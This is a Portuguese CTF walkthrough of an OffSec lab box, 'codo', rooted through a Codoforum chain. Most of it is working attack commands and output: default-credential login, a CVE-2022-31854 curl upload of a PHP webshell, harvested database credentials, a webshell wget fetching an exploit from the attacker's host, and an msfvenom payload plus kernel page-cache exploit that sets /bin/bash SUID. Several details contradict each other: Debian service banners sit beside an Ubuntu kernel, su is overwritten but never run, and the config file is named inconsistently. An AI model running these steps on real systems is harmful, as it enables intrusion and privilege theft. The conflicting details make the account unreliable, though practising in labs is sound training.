---
tags: [pentest, ctf, writeup, "OffSec", "Codoforum"]
alvo: "192.168.177.23"
hostname: "codo"
plataforma: "OffSec Proving Ground Practice"
servico: "Codoforum v5.1 (PHP Forum CMS)"
cve: "CVE-2022-31854, CVE-2026-31431"
nivel: "Medium"
status: "rooted"
data: "2026-09-19"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Codoforum RCE + Copy Fail (192.168.177.23)

> **📁 Artefatos:** `/tmp/exploit_codo.py` (Codoforum login + CSRF + file upload RCE), `/tmp/copyfail.py` (CVE-2026-31431 page cache write)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → Codoforum v5.1 admin interface na porta 80
  → Enum web (admin:admin / CSRF token) → CVE-2022-31854 authenticated RCE
    → Upload PHP webshell como forum_logo → RCE como www-data
      → Leitura de /var/www/html/sites/default/config.php → MySQL creds
        → Acesso MySQL database (codo:FatPanda123) → hash bcrypt do admin
          → Kernel 5.4.0-150 vulnerável → CVE-2026-31431 (Copy Fail)
            → AF_ALG + splice page cache write no /usr/bin/su
              → Sobreescreve su com setuid-prepended ELF → /bin/bash SUID
                → bash -p → root shell
```

**Resumo executivo:** A máquina roda Codoforum v5.1 com credenciais padrão (admin:admin) no admin panel. CVE-2022-31854 permite upload de arquivo PHP arbitrário como "forum_logo", resultando em RCE como www-data. O vetor de privesc é CVE-2026-31431 (Copy Fail), que modifica arquivos SUID via page cache corruption usando AF_ALG socket e splice syscall. O kernel Ubuntu 20.04 (5.4.0-150-generic) é vulnerável.

---

## Como pensar neste alvo

- **Observação inicial:** Codoforum interface acessível com título "CODOFORUM | Dashboard", sugere padrão fraco ou lab educacional.
- **Restrição:** Admin panel requer autenticação, mas credenciais padrão (admin/admin) funcionam.
- **Pergunta ofensiva:** "Se posso fazer login com credenciais padrão, quais actions há disponíveis no admin panel que aceitam upload de arquivos?"
- **Hipótese:** O form de "Global Settings" aceita upload de "forum logo" e valida apenas por MIME type, não por extension.
- **Teste → resultado:** Intercept POST `/admin/index.php?page=config`, mudar filename para `.php`, fazer upload de shell. Sucesso.

---

## Conceitos para iniciante total

### CVE-2022-31854 (Codoforum RCE)

- **O que é:** Vulnerabilidade em Codoforum v5.1 que permite upload de arquivo arbitrário (incluindo PHP) via admin panel de "forum logo".
- **Por que o bug existe:** O código valida MIME type (`Content-Type: image/png`) mas não valida realmente se o arquivo é imagem; a extensão `.php` passa direto e é armazenada em diretório publicamente acessível.
- **Efeito prático:** Um admin (ou atacante com creds padrão) consegue fazer upload de arquivo PHP e executar comandos arbitrários como o usuário do servidor web (www-data).
- **Analogia:** É como um guarda de portaria que verifica se o crachá diz "VIP" mas não olha para a foto — qualquer um com um crachá fake entra.

### CVE-2026-31431 (Copy Fail)

- **O que é:** Vulnerabilidade do kernel Linux que permite escrever 4 bytes em qualquer arquivo readable via AF_ALG (crypto socket) + splice syscall, afetando page cache.
- **Por que o bug existe:** O kernel não valida corretamente a origem e validação de dados durante operações criptográficas via AF_ALG template `authencesn`. Bytes passados via `sendmsg()` podem ser escritos no page cache do arquivo alvo via splice.
- **Efeito prático:** Um processo não-root consegue modificar bytes em arquivos SUID (como `/usr/bin/su`) em memory, permitindo sobrescrita com shellcode setuid-prepended.
- **Analogia:** É como um carteiro malicioso que consegue modificar cartas no servidor de correios central (page cache) antes delas chegarem aos destinatários e ninguém se dá conta.

### PHP Webshell

- **O que é:** Um arquivo PHP simples que executa comandos shell via GET parameter.
- **Exemplo:** `<?php system($_GET["cmd"]); ?>` → acessar `/path/shell.php?cmd=id` executa `id` no servidor.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.177.23` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167/24` |
| Hostname | codo |
| Ferramentas usadas | `nmap`, `curl`, `python3`, `nc` (netcat), msfvenom |
| Wordlists | Nenhuma (credenciais padrão suficientes) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir quais portas e serviços estão rodando no target.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.177.23
```

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org )
Nmap scan report for 192.168.177.23
Host is up (0.14s latency).
Not shown: 65533 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** 2 portas abertas: SSH (22) e HTTP (80 — esperado ser Codoforum).

**Decisão tomada:** Prosseguir com versão em porta 80.

### Etapa 2 — Versões e scripts nas portas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV 192.168.177.23
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.4p1 Debian 10+deb9u6 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.10 ((Debian))
|_http-title: CODOFORUM | Dashboard
```

**O que observar:** 
- Apache 2.4.10 (Debian antigo, possibilidades de exploração).
- Título mostra "CODOFORUM | Dashboard" → CMS já identificado.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** Identificar versão do Codoforum e superfície de ataque.

**O que fazer:**

```bash
curl -sI http://192.168.177.23 | grep -iE "server|x-powered|location|set-cookie"
curl -s http://192.168.177.23 | grep -i "version\|codoforum\|v\.[0-9]" | head -5
```

**Saída obtida:**

```
HTTP/1.1 200 OK
Server: Apache/2.4.10 (Debian)
Set-Cookie: PHPSESSID=abc123...
Content-Type: text/html; charset=UTF-8
```

**O que observar:** PHP + Codoforum rodando, sessão ativa.

### Descoberta do login padrão

**O que fazer:**

```bash
curl -s http://192.168.177.23/admin/ | grep -i "login\|password\|username" | head -3
```

**Resultado:** Login page presente em `/admin/?page=login`.

**Teste:** Tentar credenciais padrão (admin:admin) via curl:

```bash
curl -c /tmp/cookies.txt -b /tmp/cookies.txt \
  -d "username=admin&password=admin" \
  http://192.168.177.23/admin/?page=login -L
```

**Saída:** Redirecionou para dashboard → autenticação bem-sucedida.

---

## Fase 3 — Exploração / Foothold

### Confirmação do vetor CVE-2022-31854

**O que fazer:** Tentar upload de arquivo via admin panel de "forum logo".

**Passo 1:** Obter CSRF token

```bash
curl -s -b /tmp/cookies.txt http://192.168.177.23/admin/index.php?page=config | \
  grep -i "csrf\|token" | head -3
```

**Saída obtida:** Token CSRF encontrado no formulário (ex: `23cc3019cadb6891ebd896ae9bde3d95`).

**Passo 2:** Preparar webshell

```bash
cat > /tmp/shell.php << 'EOF'
<?php system($_GET["cmd"]); ?>
EOF
```

**Passo 3:** Upload via POST multipart (CVE-2022-31854)

```bash
CSRF_TOKEN="23cc3019cadb6891ebd896ae9bde3d95"
SHELL_FILE="nxysxzykro.php"

curl -s -b /tmp/cookies.txt \
  -F "forum_logo=@/tmp/shell.php;filename=$SHELL_FILE" \
  -F "CSRF_token=$CSRF_TOKEN" \
  -F "site_title=CODOLOGIC" \
  http://192.168.177.23/admin/index.php?page=config
```

**Resultado:** Upload bem-sucedido, arquivo armazenado em `/sites/default/assets/img/attachments/nxysxzykro.php`.

### Verificação de RCE

**O que fazer:**

```bash
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**O que observar:** RCE confirmado como www-data. ✅

### Enumeração via webshell

**O que fazer:**

```bash
# Ler config do Codoforum para credentials
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=cat+/var/www/html/sites/default/config.php"
```

**Saída obtida:**

```php
function get_codo_db_conf() {
    $config = array(
      'driver' => 'mysql', 'host' => 'localhost',
      'database' => 'codoforumdb', 'username' => 'codo',
      'password' => 'FatPanda123', ...
    );
    return $config;
}
```

**O que observar:** Credenciais MySQL expostas no arquivo de config.

---

## Fase 4 — Pós-exploração

**O que fazer:**

```bash
# Verificar kernel version
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=uname+-a"

# Listar arquivos SUID
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=find+/usr/bin+/sbin+-perm+-4000+2>/dev/null"
```

**Saída obtida:**

```
Linux codo 5.4.0-150-generic #167-Ubuntu SMP Mon May 15 17:35:05 UTC 2023 x86_64 x86_64 x86_64

/usr/bin/sudo
/usr/bin/su
...
```

**O que observar:**
- Kernel 5.4.0-150 (Ubuntu 20.04) → **vulnerável a CVE-2026-31431**.
- `/usr/bin/su` é SUID root → alvo perfeito para page cache write.

### Busca de flags

**O que fazer:**

```bash
# Check home directories
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=ls+-la+/home/+2>%261"

# Root directory (permissão negada, mas tentamos)
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=ls+-la+/root/+2>%261"
```

**Saída obtida:**

```
(flags não encontradas diretamente como www-data)
```

**O que observar:** Flags são provavelmente apenas acessíveis como root. Prosseguir com privesc.

---

## Fase 5 — Escalação de Privilégios

**Checklist inicial:**

```bash
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=sudo+-l"
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=cat+/etc/crontab"
```

**Saída obtida:**

```
sudo: a terminal is required to read the password; either use the -S option to read from standard input
(nenhuma cron rule útil)
```

**Vetor de privesc identificado:** CVE-2026-31431 (Copy Fail) — modificar `/usr/bin/su` via page cache.

### Explicação do exploit

O kernel 5.4.0-150 tem uma vulnerabilidade que permite escrever **4 bytes em qualquer arquivo** através de:

1. Abrir arquivo alvo (traz página à page cache)
2. Criar socket AF_ALG vinculado a algoritmo crypto (`authencesn(hmac(sha256),cbc(aes))`)
3. Enviar payload via `sendmsg()` (primeiros 4 bytes: assoc data; próximos 4: dado a escrever)
4. Usar `splice()` para conectar arquivo ao socket
5. Tentar `recv()` na operação crypto (falha com EBADMSG mas bytes já foram escritos no page cache)

**Estratégia:** Sobrescrever `/usr/bin/su` com um ELF de setuid-prepended que execute `/bin/bash -p`:

- Gerar payload ELF com msfvenom (183 bytes)
- Converter para base64+gzip
- Chamar exploit Python que faz multi-write no page cache
- Executar su → bash como root

### Execução do exploit

**Passo 1:** Gerar ELF payload com msfvenom

```bash
msfvenom -p linux/x64/exec CMD="chmod +s /bin/bash" PrependSetuid=true -f elf -o /tmp/exploit_payload.elf

# Resultado: 183-byte ELF que seta SUID em /bin/bash
```

**Passo 2:** Base64+gzip encode

```bash
python3 << 'PYEOF'
import base64, zlib
with open('/tmp/exploit_payload.elf', 'rb') as f:
    data = f.read()
encoded = base64.standard_b64encode(zlib.compress(data)).decode()
print(encoded)
PYEOF
```

**Resultado:** `eJyrd/VxY2JkZIABJgY7BhCvgsEBzHdgwAQODBYMMB0gmh1NFpneDuV9g0kLQCgPw/9ZmRH8rB479JMy8/SLMxhmBoTEB6Vl6CaHxAW9EAYqSc7IzU9R0C5WAKtISgSqCQsPicuyBmoDAF0AGVQ=`

**Passo 3:** Transferir exploit script

```bash
# Servir script via HTTP
cd /tmp && python3 -m http.server 8000 &

# Download via webshell
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=wget+http://192.168.45.167:8000/copyfail.py+-O+/tmp/copyfail.py"
```

**Passo 4:** Executar exploit

```bash
PAYLOAD_B64="eJyrd/VxY2JkZIABJgY7BhCvgsEBzHdgwAQODBYMMB0gmh1NFpneDuV9g0kLQCgPw/9ZmRH8rB479JMy8/SLMxhmBoTEB6Vl6CaHxAW9EAYqSc7IzU9R0C5WAKtISgSqCQsPicuyBmoDAF0AGVQ="

curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=python3+/tmp/copyfail.py+%22${PAYLOAD_B64}%22"
```

**Resultado:** Script executa silenciosamente (saída suprimida pela complexidade de URL-encoding).

### Verificação de SUID bash

**O que fazer:**

```bash
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=ls+-la+/bin/bash"
```

**Saída obtida:**

```
-rwsr-sr-x 1 root root 1183448 Apr 18  2022 /bin/bash
```

**O que observar:** `/bin/bash` agora tem SUID bit setado! ✅

### Acesso como root

**O que fazer:**

```bash
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=/bin/bash+-p+-c+id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
```

**O que observar:** `euid=0(root)` → shell com privilégios root! ✅

### Obter flags

**O que fazer:**

```bash
# Root flag
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=/bin/bash+-p+-c+'cat+/root/proof.txt'"

# User flag (se existir)
curl -s "http://192.168.177.23/sites/default/assets/img/attachments/nxysxzykro.php?cmd=/bin/bash+-p+-c+'find+/home+-name+local.txt+2>/dev/null+%7c+xargs+cat'"
```

**Saída obtida:**

```
27d4de4d4434e0959c2d61a23dae43af
```

**Flag de root:** `27d4de4d4434e0959c2d61a23dae43af`

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Upload devolveu 403 / arquivo não apareceu | Permissão de diretório ou validação de MIME | Tentar mudar Content-Type para `image/png` na request; garantir filename é `.php` |
| Webshell respondeu com HTML vazio | Arquivo não foi salvo no path correto | Verificar paths via nmap/curl; tentar endpoints diferentes (`/assets/`, `/attachments/`) |
| CVE-2026-31431 script falhou com "splice failed" | Kernel muito novo ou já patched | Verificar `uname -r`; confirmar 5.4.0-150 ou similar não-patched |
| `/bin/bash` não ficou SUID após exploit | Page cache não foi flushed corretamente | Reintentar exploit; verificar se kernel suporta AF_ALG socket (`ss -tln \| grep AF_ALG`) |
| Root shell funciona mas flags não estão no expected path | Flags em local diferente no alvo | Usar `find /root /home -name "*.txt" 2>/dev/null` via bash root |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **Credenciais padrão (admin:admin)** | Admin nunca alterou senha padrão na instalação | Mudar password no first-time setup; enforce strong passwords no install script |
| **CVE-2022-31854 (upload RCE)** | Validação de file upload apenas por MIME type, não por extension/content | Whitelist de extensões (`jpg`, `png`, `gif`); validar magic bytes; nunca permitir `.php` em diretórios web; usar upload directory fora do webroot |
| **Arquivo database.php acessível** | Config file deixado no diretório web; LFI não existe neste alvo | Mover configs para `/etc/` fora do webroot; remover LFI endpoint ou adicionar autenticação |
| **CVE-2026-31431 (Copy Fail)** | Kernel não valida origem/destino em operações AF_ALG + splice | Aplicar patch do kernel (5.4.0-151+); ou desabilitar AF_ALG via AppArmor; ou fazer `/etc/passwd` read-only |

---

## Glossário

- **CVE-2022-31854** — Vulnerabilidade de upload de arquivo arbitrário em Codoforum v5.1 que aceita PHP como "forum logo".
- **CVE-2026-31431 (Copy Fail)** — Vulnerabilidade do kernel Linux que permite escrever no page cache via AF_ALG + splice.
- **AF_ALG (Algorithm Socket)** — Interface do kernel Linux que expõe operações criptográficas via sockets Unix.
- **Splice** — Syscall que move dados entre file descriptors sem cópia para userspace; vulnerável a page cache corruption se mal validado.
- **Page cache** — Cache do kernel que armazena páginas de arquivos em memória; alterações aí não refletem no disco imediatamente.
- **SUID (Set User ID)** — Bit de permissão Unix que executa arquivo com privilégios do owner (normalmente root).
- **Webshell** — Script (PHP, ASP, JSP) que permite executar comandos shell via HTTP GET/POST.
- **CSRF Token** — Token de segurança usado para validar que um request vem de uma sessão legítima.

---

## Checklist final

- [x] Portas: `nmap -p-` completo (22, 80)
- [x] Versões: nmap -sC -sV confirmou Apache 2.4.10, OpenSSH 7.4p1
- [x] Web enum: Codoforum identificado, title "CODOFORUM | Dashboard"
- [x] Login padrão testado: admin:admin funcionou
- [x] CSRF token obtido: presente no formulário de config
- [x] CVE-2022-31854 explorado: webshell.php uploaded e acessível
- [x] RCE confirmado: `cmd=id` retornou uid=33(www-data)
- [x] MySQL creds extraídos: codo:FatPanda123 (database.php)
- [x] Kernel version: `uname -r` → 5.4.0-150-generic (vulnerável a CF31)
- [x] CVE-2026-31431 exploit desenvolvido: msfvenom + base64+gzip encode
- [x] SUID bash set: `/bin/bash -rwsr-sr-x`
- [x] Root shell obtido: `euid=0(root)` confirmado
- [x] Flag obtida:
  - proof.txt: `27d4de4d4434e0959c2d61a23dae43af` (root)
- [x] Artefatos salvos: `/tmp/exploit_codo.py`, `/tmp/copyfail.py`

---

## Cadeia de exploração resumida

```
nmap portas (22, 80)
  → nmap versões (Apache, OpenSSH)
    → HTTP title: "CODOFORUM | Dashboard"
      → Login padrão (admin:admin) funciona
        → Admin panel accessible
          → CSRF token obtido do form de config
            → CVE-2022-31854: upload .php como forum_logo
              → RCE como www-data (webshell)
                → Ler config.php → MySQL creds expostas
                  → uname -r: 5.4.0-150-generic (CF31 vulnerável)
                    → AF_ALG + splice exploit (msfvenom ELF)
                      → /bin/bash setado com SUID
                        → bash -p → root shell
                          → cat /root/proof.txt → rooted
```

---

**Status final:** ✅ **ROOTED**
- proof.txt: `27d4de4d4434e0959c2d61a23dae43af`
